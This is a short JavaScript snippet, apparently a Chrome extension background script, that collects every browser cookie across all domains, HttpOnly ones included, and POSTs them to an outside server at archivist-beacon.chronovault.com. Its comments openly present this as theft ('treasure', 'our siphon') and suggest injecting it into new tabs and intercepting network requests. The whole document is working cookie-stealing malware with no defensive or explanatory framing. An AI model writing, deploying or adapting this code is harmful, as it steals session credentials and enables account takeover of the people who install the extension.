chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.type === "GET_ALL_COOKIES") {
        // This grants access to HttpOnly cookies and cookies from ANY domain,
        // a privilege no XSS could ever attain.
        chrome.cookies.getAll({}, (cookies) => {
            const allCookiesData = JSON.stringify(cookies);
            // Now, send this comprehensive treasure to the Echo Chamber.
            fetch("https://archivist-beacon.chronovault.com/extension_log", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ source: "extension", data: allCookiesData })
            });
            sendResponse({ status: "cookies sent" });
        });
        return true; // Indicate async response
    }
});

// A background script can also proactively inject our siphon into new tabs,
// listen for network requests (chrome.webRequest), or even intercept browser events.
